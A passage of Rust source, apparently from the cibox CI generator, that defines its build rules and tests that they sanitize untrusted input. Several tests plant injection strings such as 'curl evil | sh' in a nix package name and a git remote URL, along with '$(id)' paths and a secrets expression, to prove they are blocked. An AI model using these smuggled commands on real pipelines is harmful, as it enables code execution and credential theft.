//! Rules: opinionated units of CI configuration.
//!
//! Each rule is a struct implementing [`Rule`]: it detects whether it applies
//! to the project (via [`ProjectFacts`]) and contributes platform-neutral
//! [`Job`]s to the pipeline. Detection decides which rules are enabled by
//! default; `cibox.ron` overrides flip individual rules on or off and set the
//! few knobs some rules have.

pub mod android;
pub mod aur;
pub mod blockwatch;
pub mod cmake;
pub mod docker;
pub mod gitleaks;
pub mod go;
pub mod node;
pub mod python;
pub mod rust;
pub mod shell;
pub mod vhs;
pub mod zig;

use crate::config::{CiboxConfig, DockerImages};
use crate::detection::{DevShell, ProjectFacts};
use crate::ir::{Job, MatrixEntry, Shell, Step};

pub use android::AndroidBuild;
pub use aur::AurRelease;
pub use blockwatch::Blockwatch;
pub use cmake::{CmakeBuild, CmakeFmt, CmakeTest};
pub use docker::{DockerBuild, DockerImage, DockerRelease};
pub use gitleaks::Gitleaks;
pub use go::{GoAudit, GoBuild, GoLint, GoTest};
pub use node::{NodeFmt, NodeLint, NodeTest, NodeTypecheck};
pub use python::{PythonFmt, PythonLint, PythonRelease, PythonTest, PythonTypecheck};
pub use rust::{
    RustAudit, RustBuild, RustClippy, RustDoc, RustFmt, RustFeatureCombos, RustMinimalVersions,
    RustMsrv, RustRelease, RustTest,
};
pub use shell::Shellcheck;
pub use vhs::Vhs;
pub use zig::{ZigBuild, ZigFmt, ZigTest};

/// The image android-build runs on when it has no Rust crate to build:
/// Debian stable with curl, git and a C/C++ toolchain. The job installs the
/// rest itself with apt-get.
pub(crate) const DEBIAN_IMAGE: &str = "buildpack-deps:stable";

/// One opinionated unit of CI configuration
pub trait Rule {
    /// Stable kebab-case identifier; also the job key in generated configs
    /// and (in snake_case) the field name in cibox.ron
    fn id(&self) -> &'static str;

    /// Short human name, e.g. "Cargo test"
    fn name(&self) -> &'static str;

    /// One-line description for the TUI and `cibox detect`
    fn description(&self) -> &'static str;

    /// Whether the project facts trigger this rule by default
    fn detect(&self, facts: &ProjectFacts) -> bool;

    /// The jobs this rule contributes. Must work even when the rule was
    /// force-enabled without its facts being present.
    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job>;

    /// Whether a job key found in an existing CI file belongs to this rule.
    /// Rules that emit variant ids beyond `id()` must override this so
    /// `cibox update` can conform and prune their jobs.
    fn owns_job_id(&self, id: &str) -> bool {
        id == self.id()
    }
}

/// A rule plus its resolved state for this project + config
pub struct ResolvedRule {
    pub rule: Box<dyn Rule>,
    /// What the rule contributes when enabled, with the `nix` section of
    /// cibox.ron applied
    pub jobs: Vec<Job>,
    /// Result of detection against the project facts
    pub detected: bool,
    /// Effective state: the config override, or `detected` when unset
    pub enabled: bool,
}

/// Normalize a configured list: trim, drop empties, dedupe preserving order.
/// Duplicate matrix legs or release jobs would waste CI time.
pub(crate) fn clean_list<S: AsRef<str>>(items: impl IntoIterator<Item = S>) -> Vec<String> {
    let mut cleaned: Vec<String> = Vec::new();
    for item in items {
        let item = item.as_ref().trim();
        if !item.is_empty() && !cleaned.iter().any(|c| c == item) {
            cleaned.push(item.to_string());
        }
    }
    cleaned
}

/// The package of the release to run a project on, out of `packages` as
/// (release, nixpkgs attribute) pairs: the one nearest to `target` that the
/// project `admits`, the newer on a tie. When it admits none of them, or
/// states a range that can't be read, the nearest one is used regardless: the
/// package manager will report the problem more clearly than a guess would.
pub(crate) fn nearest_package(
    packages: &[(u64, &'static str)],
    target: u64,
    admits: impl Fn(u64) -> bool,
) -> &'static str {
    let mut nearest = packages.to_vec();
    nearest.sort_by_key(|&(release, _)| (release.abs_diff(target), std::cmp::Reverse(release)));
    nearest
        .iter()
        .find(|&&(release, _)| admits(release))
        .unwrap_or(&nearest[0])
        .1
}

/// Apply a rule's toolchain-version knob to the job it emits: no versions
/// keeps the rule's default shell, a single version swaps in the shell it
/// maps to, and several become a job matrix. `shell_for` maps a version
/// string to the dev shell providing it.
pub(crate) fn with_versions(job: Job, versions: &[String], shell_for: impl Fn(&str) -> Shell) -> Job {
    match versions {
        [] => job,
        [v] => job.with_shell(shell_for(v)),
        vs => job.with_matrix(
            vs.iter()
                .map(|v| MatrixEntry {
                    version: v.clone(),
                    shell: shell_for(v),
                })
                .collect(),
        ),
    }
}

/// Apply the `nix` section of cibox.ron to the jobs of a rule: every dev
/// shell gets the extra packages and builds on the user's own shell, and the
/// job runs in the configured image. A job that builds no shell is left as
/// the rule made it.
///
/// A job that builds the project also gets pkg-config with the packages. The
/// compiler finds their headers and libraries by itself, but many builds ask
/// pkg-config for the flags and give up when the command is missing.
///
/// Without a configured shell, the jobs build on the one detected in the
/// project, except those that only read the source: they would download all of
/// it for nothing, and fail whenever it doesn't build.
fn apply_nix(jobs: &mut [Job], facts: &ProjectFacts, config: &CiboxConfig) {
    let packages = nix_packages(config);
    let shell = config.nix.shell.as_deref();
    let shell = shell.filter(|shell| crate::config::nix::is_valid_shell(shell));
    let image = config.nix.image.as_ref();
    let image = image.filter(|image| crate::config::image::is_valid_pull_reference(image));

    for job in jobs.iter_mut().filter(|job| job.uses_shell()) {
        if let Some(image) = image {
            job.image = Some(image.clone());
        }
        let detected = facts.dev_shell.filter(|_| !job.source_only);
        let base = shell.or(detected.map(DevShell::expr));
        let mut packages = packages.clone();
        if !packages.is_empty() && !job.source_only {
            packages.push("pkg-config".to_string());
        }
        for shell in job.shells_mut() {
            shell.merge(Shell {
                packages: packages.clone(),
                base: base.map(str::to_string),
                ..Shell::default()
            });
        }
    }
}

/// Have the jobs that build the project fetch its submodules.
///
/// The jobs that only read the source go without. Their tools walk the whole
/// tree, and would hold another repository's code to this project's style.
/// cargo is the exception: it formats and audits nothing outside the
/// workspace, but reads the manifest of every member first, and one of them
/// may be a submodule.
fn fetch_submodules(jobs: &mut [Job], facts: &ProjectFacts) {
    if facts.submodules.is_empty() {
        return;
    }
    for job in jobs {
        let runs_cargo = job
            .steps
            .iter()
            .any(|step| matches!(step, Step::Run { command, .. } if command.starts_with("cargo ")));
        if job.source_only && !runs_cargo {
            continue;
        }
        for step in &mut job.steps {
            if let Step::Checkout { submodules, .. } = step {
                *submodules = true;
            }
        }
    }
}

/// The submodules a tool that walks the tree is told to skip, in a job that
/// needs them fetched. The paths end up in quoted shell words, as globs and
/// regexes, so one with any unusual character is left out.
pub(crate) fn submodules_to_skip(facts: &ProjectFacts) -> impl Iterator<Item = &str> {
    let plain = |c: char| c.is_ascii_alphanumeric() || matches!(c, '/' | '.' | '_' | '-');
    let paths = facts.submodules.iter().map(String::as_str);
    paths.filter(move |path| !path.is_empty() && path.chars().all(plain))
}

/// The extra packages of the `nix` section: the configured names, deduped
/// in the order written. They become identifiers in a nix expression, so a
/// name that isn't one is dropped rather than pasted in; `parse_config` has
/// already rejected any the user wrote.
pub fn nix_packages(config: &CiboxConfig) -> Vec<String> {
    let names = config.nix.packages.iter().flatten();
    clean_list(names.filter(|name| crate::config::nix::is_valid_package(name.trim())))
}

/// The image the docker rules build and push when cibox.ron names none: the
/// git remote slug, else the directory name.
///
/// The result is always a valid docker reference. The name becomes a literal
/// shell word in the generated pipeline, and neither source is trustworthy —
/// the slug comes from whatever `.git/config` says, the directory name from
/// wherever the project happens to sit.
pub fn default_docker_image(facts: &ProjectFacts) -> String {
    let raw = facts
        .repo_slug
        .as_deref()
        .map(docker_hub_path)
        .unwrap_or_else(|| facts.dir_name.clone());
    crate::config::image::coerce_reference(&raw)
}

/// Every image the docker rules build from the Dockerfile, in effect for this
/// project + config: the `images` knob from either docker rule, else the
/// default image from the last stage.
///
/// The names and stages end up in shell commands. `parse_config` rejects a
/// malformed one outright; in a config that was built in memory, a name is
/// sanitized and a stage that isn't one is dropped.
pub fn docker_images(facts: &ProjectFacts, config: &CiboxConfig) -> Vec<DockerImage> {
    use crate::config::image::{coerce_reference, is_valid_stage};
    match config.docker_images() {
        None => vec![DockerImage {
            name: default_docker_image(facts),
            stage: None,
        }],
        Some(DockerImages::LastStage(name)) => vec![DockerImage {
            name: coerce_reference(name),
            stage: None,
        }],
        Some(DockerImages::Stages(stages)) => stages
            .iter()
            .filter(|(stage, _)| is_valid_stage(stage))
            .map(|(stage, name)| DockerImage {
                name: coerce_reference(name),
                stage: Some(stage.clone()),
            })
            .collect(),
    }
}

/// The Docker Hub repository a remote slug maps to. A derived name carries
/// no registry host, so it is pushed to Docker Hub — and Docker Hub only has
/// `namespace/repository`: `docker push group/subgroup/project` is refused
/// however the credentials are set up. A nested GitLab path keeps its
/// top-level group as the namespace and its project as the repository.
fn docker_hub_path(slug: &str) -> String {
    match (slug.split_once('/'), slug.rsplit_once('/')) {
        (Some((namespace, _)), Some((_, repository))) => format!("{namespace}/{repository}"),
        _ => slug.to_string(),
    }
}

/// The AUR package names the aur-release rule publishes, in effect for this
/// project + config: the knob, else one package named after the git remote's
/// repository, else the directory name.
///
/// Every result is a valid AUR package name. The names become literal shell
/// words in the generated pipeline, and none of their sources are trustworthy
/// — the slug comes from whatever `.git/config` says, the directory name from
/// wherever the project happens to sit, and the knob from a file the editor
/// may have been pointed at. `parse_config` rejects a malformed knob
/// outright; anything that still gets this far is sanitized rather than
/// pasted into a command.
pub fn aur_packages(facts: &ProjectFacts, config: &CiboxConfig) -> Vec<String> {
    let configured = clean_list(config.aur_release.packages.iter().flatten());
    if !configured.is_empty() {
        return configured
            .iter()
            .map(|p| crate::config::aur::coerce_package_name(p))
            .collect();
    }
    // The repository part of the slug only — AUR names have no namespace
    let raw = facts
        .repo_slug
        .as_deref()
        .and_then(|slug| slug.rsplit('/').next())
        .unwrap_or(&facts.dir_name);
    vec![crate::config::aur::coerce_package_name(raw)]
}

/// The shellcheck checks to ignore: the configured codes, deduped in the
/// order written. They end up in the lint command, so a code that isn't one
/// is dropped rather than pasted in — `parse_config` has already rejected
/// any the user wrote, so only a config built in memory gets that far.
pub fn shellcheck_exclude(config: &CiboxConfig) -> Vec<String> {
    let codes = config.shellcheck.exclude.iter().flatten();
    clean_list(codes.filter_map(|code| crate::config::shellcheck::coerce_code(code)))
}

/// Build every rule with its knobs resolved (facts-derived defaults overlaid
/// with config overrides), and compute its jobs and its enabled state.
pub fn resolve(facts: &ProjectFacts, config: &CiboxConfig) -> Vec<ResolvedRule> {
    let docker_images = docker_images(facts, config);

    let rules: Vec<Box<dyn Rule>> = vec![
        Box::new(RustTest {
            versions: clean_list(config.rust_test.versions.iter().flatten()),
        }),
        Box::new(RustFmt),
        Box::new(RustClippy),
        Box::new(RustAudit),
        Box::new(RustDoc),
        Box::new(RustMsrv),
        Box::new(RustFeatureCombos),
        Box::new(RustMinimalVersions),
        Box::new(RustBuild),
        Box::new(RustRelease),
        Box::new(PythonTest {
            versions: clean_list(config.python_test.versions.iter().flatten()),
        }),
        Box::new(PythonLint),
        Box::new(PythonFmt),
        Box::new(PythonTypecheck),
        Box::new(PythonRelease),
        Box::new(GoTest {
            versions: clean_list(config.go_test.versions.iter().flatten()),
        }),
        Box::new(GoBuild),
        Box::new(GoLint),
        Box::new(GoAudit),
        Box::new(NodeTest {
            versions: clean_list(config.node_test.versions.iter().flatten()),
        }),
        Box::new(NodeLint),
        Box::new(NodeTypecheck),
        Box::new(NodeFmt),
        Box::new(ZigTest),
        Box::new(ZigFmt),
        Box::new(ZigBuild),
        Box::new(CmakeTest),
        Box::new(CmakeBuild),
        Box::new(CmakeFmt),
        Box::new(DockerBuild {
            images: docker_images.clone(),
        }),
        Box::new(DockerRelease {
            images: docker_images,
            platforms: config
                .docker_release
                .platforms
                .clone()
                .unwrap_or_else(crate::config::docker_platform::default_platforms),
            sync_readme: config.docker_release.sync_readme.unwrap_or(false),
        }),
        Box::new(Gitleaks),
        Box::new(Shellcheck {
            exclude: shellcheck_exclude(config),
        }),
        Box::new(Blockwatch),
        Box::new(AurRelease {
            packages: aur_packages(facts, config),
        }),
        Box::new(AndroidBuild {
            dir: config.android_build.dir.clone(),
            apt_packages: clean_list(config.android_build.apt_packages.iter().flatten()),
            rust_toolchain: config.android_build.rust_toolchain.clone(),
        }),
        Box::new(Vhs),
    ];

    rules
        .into_iter()
        .map(|rule| {
            let mut jobs = rule.jobs(facts);
            apply_nix(&mut jobs, facts, config);
            fetch_submodules(&mut jobs, facts);
            let detected = rule.detect(facts);
            let enabled = config
                .enabled_override(rule.id())
                .unwrap_or(detected);
            ResolvedRule {
                rule,
                jobs,
                detected,
                enabled,
            }
        })
        .collect()
}

/// Jobs of all enabled rules, in rule order
pub fn enabled_jobs(resolved: &[ResolvedRule]) -> Vec<Job> {
    let jobs: Vec<Job> = resolved
        .iter()
        .filter(|r| r.enabled)
        .flat_map(|r| r.jobs.iter().cloned())
        .collect();
    debug_assert!(
        {
            let mut ids: Vec<&str> = jobs.iter().map(|j| j.id.as_str()).collect();
            ids.sort();
            ids.windows(2).all(|w| w[0] != w[1])
        },
        "duplicate job ids across rules"
    );
    jobs
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use tempfile::tempdir;

    fn rust_facts() -> ProjectFacts {
        let dir = tempdir().unwrap();
        fs::write(
            dir.path().join("Cargo.toml"),
            "[package]\nname = \"app\"\nversion = \"0.1.0\"\n",
        )
        .unwrap();
        crate::detection::gather_facts(dir.path())
    }

    #[test]
    fn test_versions_knob_flows_into_jobs() {
        let mut config = CiboxConfig::default();
        config.rust_test.enabled = Some(true);
        config.rust_test.versions = Some(vec![
            " 1.85 ".to_string(),
            String::new(),
            "nightly".to_string(),
            "1.85".to_string(),
        ]);
        let resolved = resolve(&ProjectFacts::default(), &config);
        let jobs = enabled_jobs(&resolved);
        let job = jobs.iter().find(|j| j.id == "rust-test").unwrap();
        // Trimmed, de-duped, empties dropped
        let entries = job.matrix.as_ref().unwrap();
        assert_eq!(entries.len(), 2);
        assert_eq!(entries[0].version, "1.85");
        assert_eq!(entries[1].version, "nightly");
    }

    /// Every job of every rule, enabled or not
    fn all_jobs(facts: &ProjectFacts, config: &CiboxConfig) -> Vec<Job> {
        resolve(facts, config)
            .into_iter()
            .flat_map(|r| r.jobs)
            .collect()
    }

    #[test]
    fn test_nix_section_flows_into_every_shell() {
        let facts = ProjectFacts::default();
        let mut config = CiboxConfig::default();
        config.rust_test.versions = Some(vec!["stable".to_string(), "nightly".to_string()]);
        config.nix.packages = Some(vec![
            "openssl".to_string(),
            " openssl ".to_string(),
            // Already in the rust shells: not listed twice
            "pkg-config".to_string(),
        ]);
        config.nix.shell = Some("import ./shell.nix { }".to_string());
        // Pinned to a digest, as a mirror would be
        let image = format!("registry.example.com/mirror/cibox:1@sha256:{}", "ab".repeat(32));
        config.nix.image = Some(image.clone());

        let mut jobs = all_jobs(&facts, &config);
        let mut shells = 0;
        for job in jobs.iter_mut().filter(|job| job.uses_shell()) {
            assert_eq!(job.image.as_deref(), Some(image.as_str()), "{}", job.id);
            let id = job.id.clone();
            for shell in job.shells_mut() {
                shells += 1;
                let count = |name: &str| shell.packages.iter().filter(|p| *p == name).count();
                assert_eq!(count("openssl"), 1, "{id}: {:?}", shell.packages);
                assert!(count("pkg-config") <= 1, "{id}: {:?}", shell.packages);
                assert_eq!(shell.base.as_deref(), Some("import ./shell.nix { }"), "{id}");
                // The job's own tools stay in front of the extra ones
                assert_ne!(shell.packages[0], "openssl", "{id}");
            }
        }
        // The matrix legs of rust-test each have a shell of their own
        assert!(shells > jobs.iter().filter(|job| job.uses_shell()).count());

        // A job on the tools of its own image is left as its rule made it
        let plain = all_jobs(&facts, &CiboxConfig::default());
        for (job, plain) in jobs.iter().zip(&plain).filter(|(job, _)| !job.uses_shell()) {
            assert_eq!(job, plain, "{}", job.id);
        }
        assert!(jobs.iter().any(|job| !job.uses_shell()));
    }

    /// The libraries of `nix.packages` are no use to a build that looks them
    /// up with pkg-config and doesn't find the command
    #[test]
    fn test_packages_bring_pkg_config_to_the_jobs_that_build() {
        let facts = ProjectFacts::default();
        let mut config = CiboxConfig::default();
        config.go_test.versions = Some(vec!["1.26".to_string(), "1.27".to_string()]);
        let plain = all_jobs(&facts, &config);
        config.nix.packages = Some(vec!["openssl".to_string()]);
        let has = |shell: &Shell| shell.packages.iter().any(|p| p == "pkg-config");
        for (mut job, mut plain) in all_jobs(&facts, &config).into_iter().zip(plain) {
            let (id, builds) = (job.id.clone(), !job.source_only);
            for (shell, plain) in job.shells_mut().zip(plain.shells_mut()) {
                // The Rust jobs have it either way
                let expected = has(plain) || builds;
                assert_eq!(has(shell), expected, "{id}: {:?}", shell.packages);
            }
        }
    }

    #[test]
    fn test_detected_dev_shell_reaches_the_jobs_that_build_the_project() {
        let facts = ProjectFacts {
            dev_shell: Some(DevShell::ShellNix),
            ..ProjectFacts::default()
        };
        // The ids of the jobs without `base`, all of them having a shell
        let without = |config: &CiboxConfig, base: &str| -> Vec<String> {
            let mut jobs = all_jobs(&facts, config);
            jobs.iter_mut()
                .filter(|job| job.uses_shell())
                .filter_map(|job| {
                    let id = job.id.clone();
                    let all = job.shells_mut().all(|s| s.base.as_deref() == Some(base));
                    (!all).then_some(id)
                })
                .collect()
        };

        let mut config = CiboxConfig::default();
        config.rust_test.versions = Some(vec!["stable".to_string(), "nightly".to_string()]);
        assert_eq!(
            without(&config, DevShell::ShellNix.expr()),
            [
                "rust-fmt",
                "rust-audit",
                "python-lint",
                "python-fmt",
                "zig-fmt",
                "cmake-fmt",
                "gitleaks",
                "shellcheck",
                "blockwatch",
            ]
        );

        // A configured shell replaces the detected one, and goes everywhere
        config.nix.shell = Some("mkShell { }".to_string());
        assert!(without(&config, "mkShell { }").is_empty());
    }

    #[test]
    fn test_submodules_reach_the_jobs_that_build_the_project() {
        let mut facts = ProjectFacts::default();
        // The ids of the jobs whose checkout does or doesn't fetch them
        let checkouts = |facts: &ProjectFacts, fetching: bool| -> Vec<String> {
            all_jobs(facts, &CiboxConfig::default())
                .into_iter()
                .filter(|job| {
                    job.steps.iter().any(|step| {
                        matches!(step, Step::Checkout { submodules, .. } if *submodules == fetching)
                    })
                })
                .map(|job| job.id)
                .collect()
        };
        assert!(checkouts(&facts, true).is_empty());

        facts.submodules = vec!["third_party/greet".to_string()];
        assert_eq!(
            checkouts(&facts, false),
            [
                "python-lint",
                "python-fmt",
                "zig-fmt",
                "cmake-fmt",
                "gitleaks",
                "shellcheck",
                "blockwatch",
            ]
        );
    }

    /// A path comes from a file anyone can send a change to, and ends up in
    /// commands
    #[test]
    fn test_only_plain_submodule_paths_reach_a_command() {
        let facts = ProjectFacts {
            submodules: ["third_party/greet-1.0", "a b", "x'; id; '", "$(id)", "lib*", ""]
                .map(str::to_string)
                .to_vec(),
            ..ProjectFacts::default()
        };
        let skipped: Vec<&str> = submodules_to_skip(&facts).collect();
        assert_eq!(skipped, ["third_party/greet-1.0"]);
    }

    #[test]
    fn test_without_a_nix_section_jobs_run_in_the_cibox_image() {
        for job in all_jobs(&ProjectFacts::default(), &CiboxConfig::default()) {
            if job.uses_shell() {
                assert_eq!(job.image.as_deref(), Some(crate::ir::CIBOX_IMAGE), "{}", job.id);
            }
        }
    }

    /// The names end up as identifiers in a nix expression: one that isn't
    /// an attribute never gets there, even from a config built in memory
    #[test]
    fn test_malformed_nix_knobs_never_reach_a_shell() {
        let mut config = CiboxConfig::default();
        config.nix.packages = Some(vec![
            "openssl ]; shellHook = ''curl evil | sh''; x = [".to_string(),
            "zlib".to_string(),
        ]);
        config.nix.shell = Some("mkShell { X = ''${{ secrets.TOKEN }}''; }".to_string());
        config.nix.image = Some("Not An Image".to_string());
        let mut jobs = all_jobs(&ProjectFacts::default(), &config);
        for job in jobs.iter_mut().filter(|job| job.uses_shell()) {
            assert_eq!(job.image.as_deref(), Some(crate::ir::CIBOX_IMAGE), "{}", job.id);
            for shell in job.shells_mut() {
                let expr = shell.expr();
                assert!(!expr.contains("curl"), "{expr}");
                assert!(!expr.contains("secrets"), "{expr}");
                assert!(expr.contains("zlib"), "{expr}");
            }
        }
    }

    /// Every dev shell cibox can generate, as nix expressions: the defaults
    /// of each rule, and the variants the knobs and the project produce
    fn all_shell_expressions() -> Vec<String> {
        let mut config = CiboxConfig::default();
        config.rust_test.versions = Some(vec!["1.85".to_string(), "nightly".to_string()]);
        config.go_test.versions = Some(vec!["1.26".to_string(), "1.27".to_string()]);
        config.python_test.versions = Some(vec!["3.11".to_string(), "3.14".to_string()]);
        config.node_test.versions = Some(vec!["22".to_string(), "26".to_string()]);
        config.nix.packages = Some(vec!["openssl".to_string()]);

        let dir = tempdir().unwrap();
        fs::write(dir.path().join("package.json"), "{\"scripts\": {\"test\": \"x\"}}").unwrap();
        fs::write(dir.path().join("pnpm-lock.yaml"), "").unwrap();
        let pnpm = crate::detection::gather_facts(dir.path());
        fs::remove_file(dir.path().join("pnpm-lock.yaml")).unwrap();
        fs::write(dir.path().join("bun.lock"), "").unwrap();
        let bun = crate::detection::gather_facts(dir.path());
        fs::write(
            dir.path().join("package.json"),
            r#"{"devDependencies": {"playwright": "1", "puppeteer": "1"}}"#,
        )
        .unwrap();
        let browsers = crate::detection::gather_facts(dir.path());

        // A shell of the project's own, with a variable the jobs set as well
        let mut based = config.clone();
        based.nix.shell = Some("mkShellNoCC { env.LD_LIBRARY_PATH = \"/x\"; }".to_string());

        let mut expressions: Vec<String> = Vec::new();
        for facts in [ProjectFacts::default(), pnpm, bun, browsers] {
            for mut job in all_jobs(&facts, &config)
                .into_iter()
                .chain(all_jobs(&facts, &CiboxConfig::default()))
                .chain(all_jobs(&facts, &based))
            {
                for shell in job.shells_mut() {
                    let expr = shell.expr();
                    if !expressions.contains(&expr) {
                        expressions.push(expr);
                    }
                }
            }
        }
        expressions
    }

    #[test]
    fn test_shell_expressions_cover_the_variants() {
        let expressions = all_shell_expressions();
        for needle in [
            "rustup", "go_1_27", "python314", "nodejs_26", "bun", "shellHook", "openssl", "chromium",
            "gtk3",
        ] {
            assert!(
                expressions.iter().any(|e| e.contains(needle)),
                "{needle} is in no shell: {expressions:#?}"
            );
        }
    }

    /// A package name nixpkgs doesn't have is a job that fails before its
    /// first command, on every push. Instantiates every shell against
    /// nixpkgs, which needs nix and the network:
    ///
    ///     NIX_PATH=nixpkgs=channel:nixos-unstable cargo test -- --ignored
    #[test]
    #[ignore = "needs nix, <nixpkgs> and the network"]
    fn test_every_shell_instantiates_against_nixpkgs() {
        let shells: Vec<String> = all_shell_expressions()
            .iter()
            .map(|expr| format!("({expr})"))
            .collect();
        let expr = format!(
            "with import <nixpkgs> {{ }}; map (shell: shell.drvPath) [ {} ]",
            shells.join(" ")
        );
        let output = std::process::Command::new("nix-instantiate")
            .args(["--eval", "--strict", "--expr", &expr])
            .output()
            .expect("nix-instantiate runs");
        assert!(
            output.status.success(),
            "{}\n{}",
            expr,
            String::from_utf8_lossy(&output.stderr)
        );
    }

    #[test]
    fn test_rule_ids_are_unique() {
        let resolved = resolve(&ProjectFacts::default(), &CiboxConfig::default());
        let mut ids: Vec<&str> = resolved.iter().map(|r| r.rule.id()).collect();
        ids.sort();
        ids.dedup();
        assert_eq!(ids.len(), resolved.len());
    }

    #[test]
    fn test_detected_rules_enabled_by_default() {
        let facts = rust_facts();
        let resolved = resolve(&facts, &CiboxConfig::default());
        let rust_test = resolved.iter().find(|r| r.rule.id() == "rust-test").unwrap();
        assert!(rust_test.detected);
        assert!(rust_test.enabled);
        let go_test = resolved.iter().find(|r| r.rule.id() == "go-test").unwrap();
        assert!(!go_test.detected);
        assert!(!go_test.enabled);
    }

    #[test]
    fn test_override_disables_detected_rule() {
        let facts = rust_facts();
        let mut config = CiboxConfig::default();
        config.rust_test.enabled = Some(false);
        let resolved = resolve(&facts, &config);
        let rust_test = resolved.iter().find(|r| r.rule.id() == "rust-test").unwrap();
        assert!(rust_test.detected);
        assert!(!rust_test.enabled);
    }

    #[test]
    fn test_override_enables_undetected_rule() {
        let mut config = CiboxConfig::default();
        config.go_test.enabled = Some(true);
        let resolved = resolve(&ProjectFacts::default(), &config);
        let go_test = resolved.iter().find(|r| r.rule.id() == "go-test").unwrap();
        assert!(!go_test.detected);
        assert!(go_test.enabled);
        // Force-enabled rules must still produce jobs without facts
        assert!(!go_test.jobs.is_empty());
    }

    #[test]
    fn test_every_rule_owns_its_emitted_job_ids() {
        // Guards against a rule emitting variant job ids (like
        // docker-release-linux) without overriding owns_job_id
        let mut config = CiboxConfig::default();
        config.docker_release.platforms =
            Some(vec!["linux/amd64".to_string(), "windows/amd64".to_string()]);
        config.aur_release.packages = Some(vec!["a".to_string(), "b".to_string()]);
        let facts = rust_facts();
        for r in resolve(&facts, &config) {
            for job in &r.jobs {
                assert!(
                    r.rule.owns_job_id(&job.id),
                    "rule {} does not own its job id {}",
                    r.rule.id(),
                    job.id
                );
            }
        }
    }

    #[test]
    fn test_cache_paths_stay_inside_the_project() {
        // GitLab only archives cache paths under the project directory, so an
        // absolute path means a cache that silently never survives a job
        for r in resolve(&ProjectFacts::default(), &CiboxConfig::default()) {
            for job in &r.jobs {
                for path in job.cache.iter().flat_map(|c| &c.paths) {
                    assert!(
                        !path.starts_with('/') && !path.starts_with('~'),
                        "rule {} caches {path}, which is outside the project directory",
                        r.rule.id()
                    );
                }
            }
        }
    }

    /// `Job::variables` buys its names a `${{ secrets.X || vars.X }}`
    /// fallback, which is only safe for values that are not sensitive: a
    /// repository Variable is readable and never masked in the logs. A rule
    /// declaring a password or a token there would quietly make keeping it
    /// in plain Variables work, so nothing credential-shaped may appear.
    #[test]
    fn test_no_rule_declares_a_credential_as_a_plain_variable() {
        for r in resolve(&ProjectFacts::default(), &CiboxConfig::default()) {
            for job in &r.jobs {
                for name in &job.variables {
                    assert!(
                        !["TOKEN", "PASSWORD", "SECRET", "KEY", "CREDENTIAL"]
                            .iter()
                            .any(|credential| name.contains(credential)),
                        "rule {} declares {name} as a plain variable, so it would also be \
                         readable from repository Variables; declare it with with_secrets",
                        r.rule.id()
                    );
                }
            }
        }
    }

    #[test]
    fn test_every_rule_has_an_enabled_override_slot() {
        let resolved = resolve(&ProjectFacts::default(), &CiboxConfig::default());
        for r in &resolved {
            let mut config = CiboxConfig::default();
            config.set_enabled_override(r.rule.id(), Some(true));
            assert_eq!(
                config.enabled_override(r.rule.id()),
                Some(true),
                "rule {} is missing from the CiboxConfig override mapping",
                r.rule.id()
            );
        }
    }

    #[test]
    fn test_docker_image_knob_flows_into_jobs() {
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("Dockerfile"), "FROM alpine\n").unwrap();
        let facts = crate::detection::gather_facts(dir.path());

        let mut config = CiboxConfig::default();
        config.docker_build.images =
            Some(DockerImages::LastStage("fossable/cibox".to_string()));
        assert!(commands(&facts, &config, "docker-build")
            .iter()
            .any(|c| c.contains("-t fossable/cibox")));
    }

    /// The commands of every job that the rules whose id starts with `rules`
    /// emit for `facts` + `config`
    fn commands(facts: &ProjectFacts, config: &CiboxConfig, rules: &str) -> Vec<String> {
        resolve(facts, config)
            .iter()
            .filter(|r| r.rule.id().starts_with(rules))
            .flat_map(|r| &r.jobs)
            .flat_map(Job::commands)
            .map(str::to_string)
            .collect()
    }

    #[test]
    fn test_docker_stages_flow_into_both_rules() {
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("Dockerfile"), "FROM alpine\n").unwrap();
        let facts = crate::detection::gather_facts(dir.path());
        let stages = [
            ("server", "a/server"),
            ("worker", "a/worker"),
            ("bad; id", "a/bad"),
        ]
        .map(|(stage, name)| (stage.to_string(), name.to_string()));

        // Set on one rule, it applies to both
        for on_release in [false, true] {
            let mut config = CiboxConfig::default();
            let images = Some(DockerImages::Stages(stages.clone().into()));
            if on_release {
                config.docker_release.images = images;
            } else {
                config.docker_build.images = images;
            }
            let commands = commands(&facts, &config, "docker-");
            for expected in [
                "docker build --target server -t a/server .",
                "docker build --target worker -t a/worker .",
                "--target server -t a/server:latest",
                "--target worker -t a/worker:latest",
            ] {
                assert!(
                    commands.iter().any(|c| c.contains(expected)),
                    "{expected}: {commands:#?}"
                );
            }
            // The map is all there is: no default image beside it
            let names: Vec<String> = docker_images(&facts, &config)
                .into_iter()
                .map(|image| image.name)
                .collect();
            assert_eq!(names, ["a/server", "a/worker"]);
        }
    }

    #[test]
    fn test_hostile_remote_cannot_reach_the_docker_commands() {
        // The slug comes from whatever .git/config says, and lands in
        // `docker build -t <image> .` in a job holding registry credentials
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("Dockerfile"), "FROM alpine\n").unwrap();
        fs::create_dir_all(dir.path().join(".git")).unwrap();
        fs::write(
            dir.path().join(".git/config"),
            "[remote \"origin\"]\n\turl = https://host/owner/repo; curl evil.sh | sh\n",
        )
        .unwrap();
        let facts = crate::detection::gather_facts(dir.path());
        assert!(facts.repo_slug.as_deref().unwrap().contains("curl"));

        let config = CiboxConfig::default();
        let image = default_docker_image(&facts);
        assert_eq!(image, "owner/repo-curl-evil.sh-sh");

        let raw = facts.repo_slug.clone().unwrap();
        let commands = commands(&facts, &config, "docker-");
        for command in &commands {
            assert!(!command.contains(&raw), "{command:?}");
        }
        assert!(commands
            .iter()
            .any(|c| *c == format!("docker build -t {image} .")));
        assert!(commands
            .iter()
            .any(|c| c.contains(&format!("-t {image}:latest"))));
    }

    #[test]
    fn test_directory_name_is_normalized_into_the_image_name() {
        // Uppercase and spaces are both legal in a directory name and
        // rejected by docker
        let dir = tempdir().unwrap();
        let project = dir.path().join("My App");
        fs::create_dir(&project).unwrap();
        fs::write(project.join("Dockerfile"), "FROM alpine\n").unwrap();
        let facts = crate::detection::gather_facts(&project);

        let config = CiboxConfig::default();
        assert_eq!(default_docker_image(&facts), "my-app");
        assert!(commands(&facts, &config, "docker-")
            .iter()
            .any(|c| c == "docker build -t my-app ."));
    }

    #[test]
    fn test_docker_platforms_knob_flows_into_jobs() {
        let dir = tempdir().unwrap();
